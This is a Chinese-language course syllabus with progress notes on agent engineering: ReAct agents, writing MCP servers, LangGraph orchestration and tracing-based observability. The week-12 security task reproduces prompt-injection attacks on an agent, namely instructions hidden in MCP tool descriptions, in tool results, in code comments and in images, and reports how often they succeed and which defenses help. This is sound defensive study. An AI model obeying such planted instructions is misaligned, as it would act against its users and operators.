### 第 12 周：Agent 基础与 MCP 协议

> **本周内容：**
> 1. [ReAct Agent 模式](#1-react-agent-模式)  
> 2. [自定义工具开发](#2-自定义工具开发)  
> 3. [MCP（Model Context Protocol）协议](#3-mcpmodel-context-protocol协议)  
> 4. [编写 MCP Server](#4-编写-mcp-server)  
> 5. [Agent + MCP 整合](#5-agent--mcp-整合)  



**课时：5天 | 技术点：30项 | 学习方式：动手实操**

#### 学习目标

- 01_深入理解 ReAct（Reasoning + Acting）Agent 模式
- 02_用 LangChain 构建带工具的 Agent
- 03_掌握 MCP（Model Context Protocol）协议规范
- 04_能编写一个标准的 MCP Server
- 05_让 Agent 通过 MCP 协议调用外部工具

#### 主讲内容

##### 1. ReAct Agent 模式

**技术点：**

- 01_ReAct 论文核心思想：Thought → Action → Observation → 循环
- 02_与你第 4 周手写的 Agent 循环的对应关系
- 03_LangChain 的 create_react_agent 实现
- 04_Agent 的工具选择策略：模型如何决定用哪个工具
- 05_Agent 的终止条件：什么时候停止循环给出最终答案

**练习任务：**

```
任务1：用 LangChain create_react_agent 创建一个带 3 个工具的 Agent
任务2：观察 Agent 的思考过程（打印中间步骤）
任务3：对比 LangChain Agent vs 你第 4 周手写 Agent 的代码量和功能
任务4：测试 Agent 在复杂任务上的多步推理能力
```

##### 2. 自定义工具开发

**技术点：**

- 06_LangChain @tool 装饰器：最简单的工具定义方式
- 07_StructuredTool：带 Pydantic 参数校验的工具
- 08_工具的 description 对 Agent 行为的影响
- 09_异步工具：async def 定义的工具
- 10_工具错误处理：handle_tool_error 参数

**练习任务：**

```
任务1：用 @tool 装饰器定义 5 个实用工具（搜索、计算、时间、翻译、数据库查询）
任务2：用 StructuredTool 定义一个带复杂参数的工具
任务3：测试工具 description 的质量对 Agent 选择准确率的影响
任务4：实现工具错误处理：工具报错时 Agent 能自动重试或换工具
```

##### 3. MCP（Model Context Protocol）协议

**要做什么：** 学习 2025-2026 年最重要的 AI 工具标准协议。MCP 让任何 AI 应用都能通过统一接口调用外部工具，就像 USB 接口统一了外设连接。

**要达到的效果：** 能编写 MCP Server，让任何支持 MCP 的客户端（Claude、Kiro、Cursor 等）都能调用你的工具。

**技术点：**

- 11_MCP 协议概述：Client-Server 架构、JSON-RPC 通信
- 12_MCP 的三大能力：Tools（工具）、Resources（资源）、Prompts（提示词模板）
- 13_MCP Server 的生命周期：initialize → 提供能力列表 → 处理调用 → shutdown
- 14_Python MCP SDK 的使用（mcp 库）
- 15_Transport 层：stdio（本地进程）、SSE（HTTP 远程）

**练习任务：**

```
任务1：安装 mcp Python SDK，阅读官方 quickstart
任务2：理解 MCP 的 JSON-RPC 消息格式（request/response/notification）
任务3：列出你日常工作中可以封装为 MCP 工具的 5 个场景
任务4：画出 MCP Client-Server 的通信时序图
```

##### 4. 编写 MCP Server

**技术点：**

- 16_用 Python mcp SDK 创建 Server
- 17_定义 Tool：名称、描述、参数 Schema、处理函数
- 18_定义 Resource：暴露数据源（如数据库内容）
- 19_错误处理与日志
- 20_测试 MCP Server：用 mcp CLI 工具或 Claude Desktop 连接测试

**练习任务：**

```
任务1：写一个 MCP Server，提供 "查询数据库" 工具（连接 SQLite）
任务2：添加第二个工具 "搜索文档"（调用你的 RAG 系统）
任务3：用 MCP Inspector 工具测试你的 Server
任务4：将 MCP Server 配置到 Claude Desktop 或 Kiro 中，验证端到端调用
```

##### 5. Agent + MCP 整合

**技术点：**

- 21_让 LangChain Agent 通过 MCP 调用外部工具
- 22_MCP vs 直接 Function Calling 的区别与优势
- 23_多个 MCP Server 的组合使用
- 24_MCP 的安全考虑：权限控制、输入校验
- 25_MCP 生态：已有的开源 MCP Server（GitHub、Slack、数据库等）

**练习任务：**

```
任务1：让你的 Agent 通过 MCP 协议调用你写的数据库查询工具
任务2：组合使用多个 MCP Server（你的 + 开源的 GitHub MCP Server）
任务3：实现权限控制：某些工具需要确认才能执行
任务4：总结 MCP 的优势：为什么比硬编码 Function Calling 更好
```

#### 北极星对齐（D2 补充，开课时再细化）

本周引入 **Agent Skills**：

- Skill = 某类任务"应该怎么做"的可复用封装（说明 + 步骤 + 参考资料），按需加载，而不是把所有知识都塞进 system prompt（progressive disclosure，渐进式上下文加载）
- `SKILL.md` 的组织方式；Skill 的触发和发现机制（按描述匹配任务）
- 分清几层：Tool（单个动作）/ MCP（标准化暴露外部能力）/ Skill（某类任务怎么做）/ Workflow（预定义流程）/ Agent（决定当前该做什么）
- 对照：Kiro 的 skills 和 steering 就是现成案例，可以直接对比自己的使用体验
- 练习方向：为产品写 1-2 个 Skill（如"变更影响分析报告"Skill），对比全量 prompt 和按需加载的 token、效果、延迟

**追加验收：**

- [x]  写出至少 1 个能被 Agent 自主发现并加载的 Skill（12f：4 个 skill，按需加载时 5 道题都选对）
- [x]  有全量 prompt vs 按需加载的 token / 效果对比数据（12f，week12 notes §6）

#### 开课复审（2026-12-10）

装了 `mcp==1.30.0`、`langchain-mcp-adapters==0.3.2`（pipenv 固定版本）。PyPI 上 mcp 已经到 2.3.0，但 adapters 0.3.2 要求 `mcp<2.0.0`，所以用 1.x 最后一版；2.x 的变化等 adapters 跟上再看。先对照**装好的代码**核实：

- **`create_react_agent` 已弃用**：`langgraph.prebuilt.create_react_agent` 标了 `LangGraphDeprecatedSinceV10`，LangChain 1.x 的正式写法是 `langchain.agents.create_agent` + middleware（中间件）。
  装好的 middleware 里和本周直接相关的有：`ToolCallLimitMiddleware` / `ModelCallLimitMiddleware`（对应第 4 周的 max_iterations）、`ToolRetryMiddleware` / `ToolErrorMiddleware`（工具失败处理）、
  `HumanInTheLoopMiddleware`（人工审批）、`LLMToolSelectorMiddleware`（工具多时先让模型挑几个）
- **MCP 协议版本**：SDK 1.30.0 的最新版本是 `2025-11-25`，支持 `2024-11-05` / `2025-03-26` / `2025-06-18` / `2025-11-25`，initialize 时双方协商版本。
  Transport（传输层）是 stdio 和 **Streamable HTTP**；原大纲写的"SSE（HTTP 远程）"在 2025-03-26 版已被 Streamable HTTP 取代（SDK 里仍保留，只为兼容旧客户端）
- MCP 除了 Server 端的 Tools / Resources / Prompts，还有 Client 端能力（sampling 让 server 借用客户端的模型、elicitation 让 server 向用户追问、roots 告诉 server 可访问的目录），本周只讲概念
- Kiro CLI 自带 `kiro-cli mcp add/list/status`，可以直接做"外部客户端调用我的 server"的验收，不需要 Claude Desktop

外部材料（只当线索，数字都未核实）：
- 《Agent 三大思考范式》：ReAct / Plan-and-Execute / Reflection 常组合使用；多 Agent 是编排方式，不是第四种范式。本周只做 ReAct，Plan-and-Execute 放到第 13 周用 LangGraph 做
- 《Skill 过多命中率断崖》：工具 / Skill 变多时选择准确率下降；四种对策是写清触发和不触发场景、progressive disclosure（渐进式披露）、语义路由（先检索出相关工具再交给模型）、拿不准时反问。文中的 80% → 13.6% 要用自己的实验验证
- 《意图识别与路由》：Function Call / 提示词分类 / RAG 分类 / 微调四种方案，和上一条的工具路由是同一个问题；对照 04b 的 router
- 《MCP 高并发》：MCP 有会话（`Mcp-Session-Id`），不能像无状态 HTTP 那样随便负载均衡；状态外置或粘滞路由。本周只演示 stateful vs stateless 的区别，部署留第 17 周
- 《Coding Agent 演进》：One Action Multiple Surface（同一个业务函数同时给 UI 和 MCP 调用），所以本周的工具先写成普通函数，再分别包装成 LangChain 工具和 MCP 工具

调整：
- **工具换成北极星产品的代码库工具**：原大纲的"查询数据库（SQLite）""搜索文档"改为对 httpx 0.29.0（第 10 周的语料）的 `search_docs`（dense top-20 → rerank）、`find_symbol`、`get_callers` / `get_callees` / `get_impact`（第 10 周 10f 的调用图）、`read_source`。
  业务函数写一次，第 4 周 ToolRegistry、LangChain、MCP 三种包装复用
- §1 对比对象明确为第 4 周的 `run_agent`：同一组工具、同一组题，比答案、步数、token
- §3 / §4 先用手写 JSON-RPC（对 stdio 子进程收发原始消息）看协议本身，再用 SDK；和第 1 周"不用 SDK 发 HTTP"同一个思路
- §5 的安全部分承接 `cross_week_deferrals.md` 分流来的 **instruction hierarchy（指令层级：system > user > 工具返回内容）/ trust boundary（信任边界）**：
  tool poisoning（工具描述里藏指令）和工具结果里的 indirect prompt injection（间接提示注入），加上第 11 周 11a 留下的图片注入；只做攻击复现和轻量防护（结果加隔离标记、副作用工具人工审批、最小权限），护栏工程留第 15 周
- 开源 MCP Server 用官方的 git server（`mcp-server-git`，Python，只给只读工具）；原计划的 filesystem server 是 npm 包，公司 npm 源里没有，没用；GitHub MCP Server 需要 token 和外网，不用
- Agent Skills（北极星对齐）和"工具太多怎么选"分成两个任务

任务拆分（一个任务一个文件）：
- 12a：`create_agent` + 代码库工具（`@tool`、Pydantic 参数、异步工具、错误处理），和第 4 周 `run_agent` 对比
- 12b：手写 JSON-RPC 走一遍 MCP 生命周期（initialize → initialized → tools/list → tools/call → resources → prompts → 错误）
- 12c：用 FastMCP 写代码库 MCP Server（tools + resources + prompts、tool annotations、structured output），stdio 和 Streamable HTTP 两种跑法，接入 Kiro CLI
- 12d：Agent 通过 `langchain-mcp-adapters` 同时用两个 MCP Server（自己的 + 官方 git server），做"看 git diff → 找改动的函数 → 影响分析 → 保存报告"的闭环；对比直接 function calling 的开销；保存报告要人工审批
- 12e：MCP 安全：tool poisoning、工具结果注入、图片注入的复现和防护
- 12f：Agent Skills：`SKILL.md` + 按需加载，对比全量 prompt 的 token 和效果
- 12g：工具变多时的选择：全量 / LLM 预选 / embedding 语义路由，在不同工具数量下的准确率和 token

#### 本周验收标准

- [x]  能用 LangChain 构建带多工具的 ReAct Agent
- [x]  理解 MCP 协议规范并能画出通信流程
- [x]  独立编写了一个 MCP Server（至少 2 个工具）
- [x]  MCP Server 能被外部客户端成功调用（SDK 客户端、langchain-mcp-adapters；Kiro CLI 因公司 MCP registry 解析失败没接成）
- [x]  理解 MCP 在 AI 工具生态中的定位

**实际完成情况（2026-12-10）：** 7 个任务文件（12a-12g），结果见 `src/week12_agent_mcp/docs/notes.md`（§8 是本周总结）。
- 12a：`codebase_tools.py`（httpx 代码库工具，业务函数写一次）+ `adapters.py`；create_agent 和第 4 周 run_agent 成本一样；关思考的 kimi 会对"像常识"的题跳过工具（开思考补跑后不再出现），判分加了"必须有工具证据"
- 12b：手写 JSON-RPC 走 MCP 生命周期；SDK 1.30.0 对"工具不存在"返回 isError、对"方法不存在"返回 -32602，和规范不一致
- 12c：`codebase_server.py`（stdio / Streamable HTTP / stateless）；stateful 会话重启后 404；Kiro CLI 接入没做成
- 12d：代码库 server + 官方 git server + 人工审批，跑通"git diff → 函数 → 影响 → 报告"；会话复用 30 ms / 次，不复用 1.6 s
- 12e：工具描述投毒在工具没被调用时就生效，不设防全部中招；prompt 防护对开思考的 kimi 降到 0/3，对关思考的 kimi 无效；代码注释注入 0/8、图片注入 0/12；扫描和描述固定是确定性防护
- 12f：`framework/skills.py` + 4 个 skill；无 skill 格式 0/4，有 skill 4/4；按需加载选对 5/5（开思考补跑结论不变；"全量会跳过证据"是关思考的现象）
- 12g：143 个工具全量仍 11/12（开思考 12/12，贵 5.2 倍）；LLM 预选 12/12、省一半；embedding 路由召回 9/12

---

## 阶段四：编排、可观测性与 Harness（第 13-16 周）

> 目标：让复杂 Agent 稳定运行，具备工程化的调试、评估与基本容错能力。

---

### 第 13 周：LangGraph 状态机编排

> **本周内容：**
> 1. [从 while 循环到状态图](#1-从-while-循环到状态图)  
> 2. [条件边与分支逻辑](#2-条件边与分支逻辑)  
> 3. [Human-in-the-Loop（人工介入）](#3-human-in-the-loop人工介入)  
> 4. [子图与模块化](#4-子图与模块化)  
> 5. [实战：构建一个多步骤 Agent](#5-实战构建一个多步骤-agent)  



**课时：5天 | 技术点：25项 | 学习方式：动手实操**

#### 学习目标

- 01_理解为什么 while 循环做 Agent 不够用（无法暂停、无法分支、无法回溯）
- 02_掌握 LangGraph 的核心概念：State、Node、Edge、Conditional Edge
- 03_能用 LangGraph 构建多节点的复杂 Agent 工作流
- 04_掌握 Human-in-the-Loop（人工介入）模式
- 05_理解 Checkpoint（检查点）与状态持久化

#### 主讲内容

##### 1. 从 while 循环到状态图

**技术点：**

- 01_while 循环 Agent 的局限：无法暂停等待人工确认、无法并行执行、无法回退
- 02_状态机（State Machine）的基本概念
- 03_LangGraph 的设计理念：Agent 是一个图（Graph），不是一个链（Chain）
- 04_State：用 TypedDict 定义 Agent 的全局状态
- 05_Node：图中的每个节点是一个处理函数

**练习任务：**

```
任务1：安装 langgraph，跑通官方 quickstart
任务2：定义一个 AgentState（messages, current_step, tool_results）
任务3：画出你第 4 周 Agent 的流程图，标注哪些地方需要分支/暂停
任务4：用 LangGraph 重写第 4 周的 Agent，对比代码结构
```

##### 2. 条件边与分支逻辑

**技术点：**

- 06_Edge：节点之间的连接
- 07_Conditional Edge：根据状态决定下一步走哪个节点
- 08_END 节点：图的终止条件
- 09_路由函数：检查状态，返回下一个节点名
- 10_多分支场景：根据用户意图走不同的处理流程

**练习任务：**

```
任务1：实现条件路由：如果模型返回 tool_calls 走"执行工具"节点，否则走"输出结果"节点
任务2：实现多分支：根据用户意图分流到"查询"、"创建"、"删除"三个不同节点
任务3：实现循环：工具执行后回到"模型思考"节点，直到模型决定结束
任务4：可视化你的图结构（LangGraph 支持导出为 Mermaid 图）
```

##### 3. Human-in-the-Loop（人工介入）

**技术点：**

- 11_interrupt_before / interrupt_after：在指定节点前/后暂停等待人工确认
- 12_应用场景：执行危险操作前（如删除数据）需要人工确认
- 13_状态持久化：暂停后状态不丢失，人工确认后继续执行
- 14_Checkpoint：LangGraph 的状态快照机制
- 15_MemorySaver vs SqliteSaver：不同的持久化后端

**练习任务：**

```
任务1：实现一个 Agent，在执行"发送邮件"工具前暂停等待用户确认
任务2：用 MemorySaver 实现状态持久化，验证暂停后能恢复
任务3：实现"拒绝"逻辑：用户拒绝后 Agent 换一种方案
任务4：实现多步确认：复杂任务的每一步都需要人工确认
```

##### 4. 子图与模块化

**技术点：**

- 16_SubGraph：将复杂图拆分为多个子图
- 17_子图的输入输出接口定义
- 18_子图复用：同一个子图在不同场景中使用
- 19_并行节点：多个节点同时执行
- 20_错误处理节点：专门处理异常的节点

**练习任务：**

```
任务1：将 RAG 检索逻辑封装为一个子图
任务2：将工具执行逻辑封装为另一个子图
任务3：在主图中组合使用两个子图
任务4：实现并行节点：同时查询多个数据源
```

##### 5. 实战：构建一个多步骤 Agent

**技术点：**

- 21_需求：构建一个"研究助手"Agent（搜索 → 分析 → 总结 → 输出报告）
- 22_状态设计：research_topic, search_results, analysis, final_report
- 23_节点设计：search_node, analyze_node, summarize_node, output_node
- 24_错误恢复：某个节点失败时的重试逻辑
- 25_完整的图可视化与测试

**练习任务：**

```
任务1：设计"研究助手"的状态和节点
任务2：实现完整的图并跑通
任务3：加入错误处理：搜索失败时重试 3 次
任务4：加入 Human-in-the-Loop：分析结果需要用户确认后才生成报告
```

#### 北极星对齐（D2 补充，开课时再细化）

本周引入 **Multi-Agent**，但它是需要实验验证的架构选择，不是产品必须采用的架构：

- 常见模式：Supervisor / Orchestrator-Worker、Generator-Verifier、并行子任务
- 原则：Single-Agent 优先；多 Agent 会带来上下文交接、延迟和协调成本，是否值得由数据决定（和 04b router 同一个思路）
- 对照实验：在同一批代码库问答/影响分析任务上对比三种方案
  - A：Single Agent
  - B：Orchestrator + Research Agent
  - C：Orchestrator + Research Agent + Verifier Agent
- 对比指标：任务完成率、证据准确率、影响范围召回率、错误结论比例、平均延迟、token 成本
- A2A（Agent-to-Agent 协议）只作拓展阅读；工具接入主线用 MCP 已经够用

**追加验收：**

- [x]  有 A/B/C 三方案对比表，并写出"产品最终采用哪种架构、为什么"（13f，week13 notes §6.3；13g 补测和交叉验证后修订为 §7.7）

#### 开课复审（2026-12-10）

装的是 `langgraph==1.3.0`（第 9 周随 langchain 带进来的，`langgraph-checkpoint==4.3.2`），API 对照**装好的源码**核实。和原大纲的差别：

- **人工介入的推荐写法是在节点里调用 `interrupt()`**，恢复用 `Command(resume=...)`；`interrupt_before` / `interrupt_after`（静态断点）仍可用（据教练对官方文档的了解，主要用于调试；本机源码里没有这句话）。两种都要配 checkpointer（检查点保存器）和 `thread_id`。**恢复时节点从头重新执行**（`interrupt()` 的 docstring 原话），所以 `interrupt()` 之前不能放有副作用的操作
- `MemorySaver` 现在叫 `InMemorySaver`（旧名是别名）；SQLite 后端是单独的包 `langgraph-checkpoint-sqlite`（13c 再装，3.1.3 兼容当前版本）
- 节点除了返回状态更新，还能返回 `Command(goto=..., update=...)`，在节点里决定下一步；`Send` 用于运行时决定扇出几个并行分支（map-reduce）
- 节点级的 `RetryPolicy`、`TimeoutPolicy`、`CachePolicy`：原 §4/§5 的"错误处理节点""重试 3 次"先用它们，自己写错误节点只处理重试后仍失败的情况
- 状态字段的 reducer（归并函数，如 `Annotated[list, add_messages]`）决定多个节点写同一个字段时怎么合并，并行节点必须用
- `get_state_history` + 从旧 checkpoint 重放（time travel，时间回溯），原大纲没有
- Store（跨 thread 的长期记忆）和 checkpointer（单个 thread 的状态）是两回事；承接 `cross_week_deferrals.md` 的"Context Engineering 系统化"，也对应小记 891264 "硬切窗口 + 外部记忆"的说法（待验证）
- Functional API（`@entrypoint` / `@task`）只了解，本周用 Graph API

**和北极星的对接**：原 §5 的"研究助手"改成"变更影响报告"：规划 → 逐步查代码（第 12 周的 `codebase_tools`）→ 汇总 → 人工确认 → 写报告，同时完成 `cross_week_deferrals.md` 分流过来的 **Plan-and-Execute（先规划再执行）vs ReAct** 对比。Multi-Agent A/B/C 实验用同一批任务。

**外部材料**（只当线索，结论以本项目实验为准）：
- 小记 94179460：Router / Sequence / Supervisor / Hierarchical / Peer-to-Peer 五种架构，称 Supervisor 最常见；B、C 方案都属于 Supervisor
- 小记 307264：多 Agent 并行带来等待和上下文切换成本；389696：多个 Agent 共用一个工具时的冲突与池化（第 12 周的 MCP Server 是否并发安全，13f 顺带看）
- 小记 187136：MCP 连工具、A2A 连 Agent；A2A 仍只作拓展阅读
- 教练所知的两篇 2025 年文章（未在本机核实原文）：Anthropic 介绍多 Agent 研究系统时说多 Agent 的 token 约是普通对话的 15 倍；Cognition 的 "Don't Build Multi-Agents" 认为子 Agent 之间丢上下文会导致结论冲突。13f 用自己的数据检验

**模型**：方舟 kimi-k3.1-pro 只剩约 5 万（2026-12-10 查询）。其他可用免费额度：方舟 glm-5.4 / deepseek-v4.1-flash / doubao-seed-2.1-pro / deepseek-v4-pro 各约 50 万，SCNet-Max 约 3000 万（12-17 到期，无自动停止），百炼 deepseek-v4.1-flash-1017 约 98 万。13a 先用第 12 周 12a 的 12 道题给候选模型做一次 agent 试跑，选出本周主力模型。

**任务拆分**（一个文件一个任务）：
- 13a 从 while 循环到状态图：手写 StateGraph（State、reducer、Node、条件边、循环）重做第 4 周 run_agent，和 create_agent 的图对照；Mermaid 可视化；stream_mode；候选模型试跑
- 13b 分支与并行：路由函数 vs `Command`；按问题类型分流（Router 工作流）vs 让 Agent 自己决定；`Send` 并行查多个数据源；`RetryPolicy` 和错误节点
- 13c Checkpoint 与人工介入：`interrupt()` 审批有副作用的工具（批准 / 修改参数 / 拒绝后换方案）；SqliteSaver 跨进程恢复；`get_state_history` 和时间回溯；和 12d 的 HumanInTheLoopMiddleware 对照
- 13d 状态、记忆与上下文：第 2 周 Section 3 的滑动窗口 / 摘要压缩做成图里的节点；thread 内状态 vs Store 长期记忆；长任务上"摘要压缩"vs"硬切窗口 + 外部记忆"对比
- 13e 子图与 Plan-and-Execute：检索子图 + 工具子图组成"变更影响报告"；Plan-and-Execute vs ReAct 在同一批任务上比完成率、证据、token
- 13f Multi-Agent A/B/C：Single / Orchestrator + Research / + Verifier，指标见上面北极星对齐；写出产品架构结论
- 13g（补做）动态多 Agent：固定 fan-out vs 主 Agent 按需派生子 Agent，广度型 / 读源码型 / 窄题；写代码的 coder + 只读 reviewer vs 自查

**实际完成情况（2026-12-11 完成）：** 结果见 `src/week13_langgraph/docs/notes.md`。
- 准备（00）：qwen3-vl-rerank 额度不够，search_docs 改用方舟 doubao-seed-2.1-lite listwise 重排，在 10a 评测集上不比专用 reranker 差
- 13a：`react_graph.py` 手写图，和 create_agent 消息序列一致；reducer、stream_mode、普通线程池丢 LangGraph 上下文的坑。12a 的题在 10 个候选配置上全部 12/12（到顶），按额度选 SCNet-Max 为主、方舟 glm-5.4 交叉验证；修了 12a 拒答判分的漏洞
- 13b：路由函数 vs Command（不写 path_map / 返回类型时图画不对）、Send 并行、默认 RetryPolicy 会重试业务异常、TimeoutPolicy 只支持 async 节点、CachePolicy；原计划"查询 / 创建 / 删除分流"换成按问题类型的 Router 工作流：省 32-55% prompt token，错误都来自分类，加"信息不够就升级到 Agent"后强制分错的 4 次全部救回
- 13c：`react_graph` 加 `review` 节点（`interrupt()` 审批 approve / edit / reject）；interrupt 之前的代码恢复时会重跑；没有 checkpointer 时能暂停但不能恢复；SqliteSaver 跨进程恢复不重做模型调用；时间回溯分叉；真实模型 4 个场景都按审批改了报告。SCNet 中途断网后从检查点接着跑完
- 13d：Store vs State、RemoveMessage、只在用户消息处切；10 轮对话 4 种策略：window 丢用户约束，summary 丢精确名单（4 次错 2 次）且每次会话压缩花 1.1-1.9 万 token，硬切 + 归档 + recall 全对；这个规模下 token 差别不大
- 13e：`hard_tasks.py` 8 道多步变更影响题（13f 共用）；子图两种接法、interrupt 冒泡、`stream(subgraphs=True)`；ReAct vs Plan-and-Execute 都全对，P&E token 2.8 倍、耗时 3 倍；去掉 `get_impact` 后 ReAct 9/10、P&E 8/10（计划方向错、漏第二跳，replanner 没发现）。原 §5 的"研究助手"由这批影响分析题代替。（更正 2026-12-11：第一版写的 ReAct 10/10 来自代码 bug，ReAct 分支其实还带着 get_impact）
- 13f：A Single / B Orchestrator + Research / C + Verifier。窄题上 A 16/16、9/10，B 15/16、9/10 且转述时写错名字，C 16/16、10/10；B token 约 5-6 倍、C 17-18 倍，校验员 19 次退回里 15 次初稿已对。第一版结论"产品采用 Single Agent"太绝对，13g 补测后修订
- 13g（补做，2026-12-11，用户指出 13f 只测了窄题和固定拓扑）：A Single / F 固定 fan-out / D 动态派生（主 Agent 有 `delegate` 工具）在广度型题（4 个改动点）、读源码型题（16-90 个函数）、窄题上比；写代码题 c1-c5（`coding_sandbox.py`：副本里改 httpx，隐藏测试验收）比 S / 自查 / 只读 reviewer。SCNet-Max 上工具弱时单 Agent 4/12、动态委派 9/12、固定拆分 1/12（拆分器看不到工具，把方向写反），换 glm-5.4 / qwen4-max / kimi 交叉验证三种都对，差距取决于模型；读 90 个函数都全对，多 Agent 省 token 不省时间；写代码评审一轮 14/15 → 15/15，自查和独立 reviewer 一样。**产品：默认 Single Agent + 按需派生子 Agent + 确定性校验，写代码时评审一轮**。本周总结在 week13 notes §8

#### 本周验收标准

- [x]  掌握 LangGraph 的 State、Node、Edge、Conditional Edge
- [x]  实现了带条件分支和循环的 Agent 图
- [x]  实现了 Human-in-the-Loop 模式
- [x]  构建了一个多节点的"研究助手"Agent（改为变更影响分析：13c 审批报告、13e Plan-and-Execute）
- [x]  能可视化图结构并解释每个节点的作用

---

### 第 14 周：可观测性（Observability）— Agent 调试命脉

> **本周内容：**
> 1. [为什么 Agent 需要可观测性](#1-为什么-agent-需要可观测性)  
> 2. [Trace 分析与问题定位](#2-trace-分析与问题定位)  
> 3. [成本监控与优化](#3-成本监控与优化)  
> 4. [Prompt 版本管理与实验](#4-prompt-版本管理与实验)  



**课时：5天 | 技术点：20项 | 学习方式：动手实操**

#### 学习目标

- 01_理解为什么 Agent 比普通程序更难调试（非确定性、多步骤、黑盒模型）
- 02_掌握 LangSmith / LangFuse 的接入与使用
- 03_能通过 Trace 树图定位 Agent 的问题节点
- 04_掌握 Prompt 版本管理与 A/B 测试
- 05_建立"没有可观测性就不要上线"的工程意识

#### 主讲内容

##### 1. 为什么 Agent 需要可观测性

**技术点：**

- 01_Agent 调试的三大难题：非确定性输出、多步骤链路、模型是黑盒
- 02_传统 print/log 的局限：看不到完整的调用链路
- 03_Trace（链路追踪）的概念：记录每一步的输入、输出、延迟、Token 消耗
- 04_可观测性工具对比：LangSmith（官方）、LangFuse（开源）、Phoenix（本地）
- 05_选型建议：学习用 LangSmith，生产用 LangFuse（可私有部署）

**练习任务：**

```
任务1：注册 LangSmith 账号，获取 API Key
任务2：在你的 LangGraph Agent 中接入 LangSmith（只需设置环境变量）
任务3：运行 Agent，在 LangSmith 网页上查看 Trace
任务4：找到一次"Agent 回答错误"的 Trace，分析是哪一步出了问题
```

##### 2. Trace 分析与问题定位

**技术点：**

- 06_Trace 树结构：父 Span → 子 Span 的层级关系
- 07_每个 Span 的关键信息：输入、输出、延迟、Token 数、模型名
- 08_定位检索问题：Retriever Span 的输入（query）和输出（documents）
- 09_定位生成问题：LLM Span 的完整 Prompt 和 Response
- 10_定位工具问题：Tool Span 的参数和返回值

**练习任务：**

```
任务1：故意让 Agent 犯错（给一个它无法回答的问题），通过 Trace 定位失败原因
任务2：分析一次 RAG 回答错误的 Trace：是检索错了还是生成错了？
任务3：找出延迟最高的 Span，分析性能瓶颈
任务4：对比同一问题在不同 Prompt 版本下的 Trace 差异
```

##### 3. 成本监控与优化

**技术点：**

- 11_Token 消耗的自动统计（按 run、按用户、按时间段）
- 12_成本异常告警：某次调用消耗异常高时报警
- 13_成本优化策略：缓存、摘要压缩、小模型路由
- 14_延迟监控：P50、P95、P99 延迟指标
- 15_错误率监控：工具调用失败率、模型拒绝率

**练习任务：**

```
任务1：统计你的 Agent 在 20 次调用中的总 Token 消耗和费用
任务2：找出消耗最高的那次调用，分析原因（是不是上下文太长？）
任务3：实现缓存：相同问题的第二次调用直接返回缓存结果，对比成本
任务4：设置一个"单次调用不超过 5000 Token"的告警阈值
```

##### 4. Prompt 版本管理与实验

**技术点：**

- 16_在 LangSmith 中管理 Prompt 版本
- 17_A/B 测试：同一问题用不同 Prompt 版本，对比效果
- 18_Prompt 回滚：新版本效果差时快速回退
- 19_数据集（Dataset）：建立标准测试集
- 20_自动化评估：对测试集批量运行并打分

**练习任务：**

```
任务1：在 LangSmith 中创建一个 Prompt，发布 v1 版本
任务2：修改 Prompt 发布 v2，对比两个版本在 10 个问题上的表现
任务3：创建一个包含 20 个问题+标准答案的 Dataset
任务4：对 Dataset 批量运行 Agent，统计正确率
```

#### 开课复审（2026-12-11）

**和原大纲的差别：**

- **2025-2026 的标准是 OpenTelemetry（OTel，开放的追踪标准）**：trace（一次完整请求的追踪）由 span（其中一步：一次模型调用、一次工具调用、一个图节点）组成父子树；GenAI semantic conventions（生成式 AI 语义约定，`gen_ai.*` 属性：模型名、输入 / 输出 token 等）统一了字段名。LangSmith、Langfuse、Phoenix 都能收 OTel 数据，所以先学标准，再看工具
- **先手写再用工具**（和本课程的一贯做法一致）：用 LangChain callbacks 自己记录 span 树，看清 trace 里到底有什么；再换成 OTel SDK + OpenInference 自动埋点
- **工具选型**：主线用 **Phoenix**（Arize 开源，`pip` 安装，本机运行，数据不出本机）。LangSmith 是云服务，要注册账号并把 prompt 和工具结果上传到第三方，需要用户同意后再做；Langfuse 私有部署要 Docker 跑 Postgres / ClickHouse / Redis 等多个服务，只做概念对照（小记 94146168：Langfuse 适合私有化部署）
- **Agent 特有的观测点**（小记 532512）：只看日志看不出模型"说一套做一套"——要对比"回答里声称用了什么"和"trace 里实际调用了什么"。第 13 周 13f 的证据检查（回答里的符号是否存在）就是这类检查，本周做成挂在 trace 上的自动评估
- **原 §4 Prompt 版本管理与 Dataset**：第 2 周已有 prompt 模板库 + 版本 + 实验 runner，第 16 周做完整评估。本周只做"把 trace 变成测试用例"：线上失败的 trace 一键加进回归集
- **用第 13 周的真实问题做练习**：13f 的 B 方案转述时写错名字、13e 的 P&E 计划方向错、SCNet 429 限流和断连——不用"故意制造错误"，用 trace 去定位这些已知问题
- 工程欠账：70 MB 的 embedding JSON 缓存（每次整体读写）在 14d 的缓存部分换成 SQLite

**任务拆分**（一个文件一个任务）：
- 14a 手写 tracer：callbacks → span 树（输入、输出、延迟、token、模型名、父子关系），存 JSONL；看 13e / 13f 的一次运行长什么样
- 14b OpenTelemetry + Phoenix：GenAI 语义约定、OpenInference 自动埋点、本机 Phoenix 界面；和手写 tracer 对照
- 14c 用 trace 定位问题：13f B 方案写错名字是哪一层出的错、13e P&E 计划方向错、检索错还是生成错；延迟最高的 span
- 14d 成本与延迟监控：按 run / 模型 / 节点统计 token、P50 / P95、错误率（含 429）、单次预算告警；缓存（SQLite）前后对比
- 14e trace 上的在线评估：证据检查、"声称 vs 实际调用"对比挂在 trace 上；失败 trace 转成回归用例

**实际完成情况（2026-12-11 完成）：** 结果见 `src/week14_observability/docs/notes.md`。
- 14a：`framework/tracing.py` 的 `SpanTracer`；工具在普通线程池里执行时 span 彻底丢失；真实运行时间几乎全在模型调用上；回调里的节点名只是最内层的，按祖先路径汇总才分得开嵌套 Agent
- 14b：Phoenix 服务端单独一个 pipenv（和 mcp==1.30.0 冲突）；本机 4317 被别的进程占用，导出器显式发 6006 HTTP；自动埋点和手写 tracer span 一一对应；OpenInference 在一次运行里静默丢了 1 个 span 的 token；手动 span 用 OTel GenAI 属性名
- 14c：自动归因（没查到 / 转述丢了 / 中途提到最后丢了 / 查到没用上）+ 编出的名字第一次出现在哪个 span；20 次运行里 9 个漏掉的关键词 8 个是"没查到"；P&E 计划方向错可以直接从 trace 读出；重试只在 error span 里看得到；tracer 补记 tool_calls 参数
- 14d：P95 是 P50 的 2-3 倍、同题三次 token 最多差 1.8 倍；固定阈值告警忽响忽不响、要按设计分开定，答错的 5 次只抓到 3 次；embedding 缓存换 SQLite（139→53 MB，加一条 5.4 s→45 ms）；LLM 精确缓存在 Agent 里只命中第一次调用（命中时 total_cost=0 改了历史）
